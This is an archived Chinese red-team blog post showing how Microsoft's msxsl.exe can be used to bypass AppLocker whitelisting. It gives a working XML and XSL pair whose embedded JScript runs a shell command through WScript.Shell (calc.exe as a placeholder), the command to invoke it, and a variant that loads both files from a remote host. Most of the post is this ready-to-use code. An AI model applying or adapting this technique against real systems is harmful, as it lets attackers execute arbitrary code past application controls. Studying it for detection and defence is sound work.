---
title: Bypass AppLocker With MSXSL.EXE
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/AppLocker_Bypass_MSXSL.html
published_at: '2017-07-07'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Red Team
- Hack
- 半吊子程序猿
- web
summary: 关于XSLT之前已经有几篇文章进行介绍了，Hack With XSLT，XXE with XSL，Xsl Exec Webshell ，今天分享一个通过MSXSL.exe绕过Applocker的方法。msxsl.exe是微软用于命令行下处理XSL的一个程序，所以通过他，我们可以执行JavaScript进而执行系统命令。...
license: 版权归原作者所有
content_hash: sha256:28816664e33955e6324e388e4cac3c7f5472f3a26660abe7eb675e0f5c2946dc
---

> **原文标题**：Bypass AppLocker With MSXSL.EXE
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/AppLocker_Bypass_MSXSL.html>
> **发布日期**：2017-07-07 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

关于XSLT之前已经有几篇文章进行介绍了，[Hack With XSLT](https://evi1cg.github.io/archives/Hack_With_XSLT.html)，[XXE with XSL](https://evi1cg.github.io/archives/xxe_with_xsl.html)，[Xsl Exec Webshell](https://evi1cg.github.io/archives/Xsl_Exec_Webshell.html) ，今天分享一个通过MSXSL.exe绕过Applocker的方法。
msxsl.exe是微软用于命令行下处理XSL的一个程序，所以通过他，我们可以执行JavaScript进而执行系统命令。下载地址为：[戳我](https://www.microsoft.com/en-us/download/details.aspx?id=21714)

msxsl.exe 需要接受两个文件，XML及XSL文件，命令行操作如下：

```stylus
msxsl.exe demo.xml exec.xsl
```

demo.xml

```xml
<?xml version="1.0"?>
<?xml-stylesheet type="text/xsl" href="exec.xsl" ?>
<customers>
<customer>
<name>Microsoft</name>
</customer>
</customers>
```

exec.xsl

```xml
<?xml version='1.0'?>
<xsl:stylesheet version="1.0"
xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
xmlns:msxsl="urn:schemas-microsoft-com:xslt"
xmlns:user="http://mycompany.com/mynamespace">

<msxsl:script language="JScript" implements-prefix="user">
   function xml(nodelist) {
var r = new ActiveXObject("WScript.Shell").Run("cmd /c calc.exe");
   return nodelist.nextNode().xml;

   }
</msxsl:script>
<xsl:template match="/">
   <xsl:value-of select="user:xml(.)"/>
</xsl:template>
</xsl:stylesheet>
```

![1.gif](./images/01.gif)

同样的，msxsl.exe可以远程加载，具体方式如下：

```awk
msxsl https://evi1cg.github.io/scripts/demo.xml https://evi1cg.github.io/scripts/exec.xsl
```
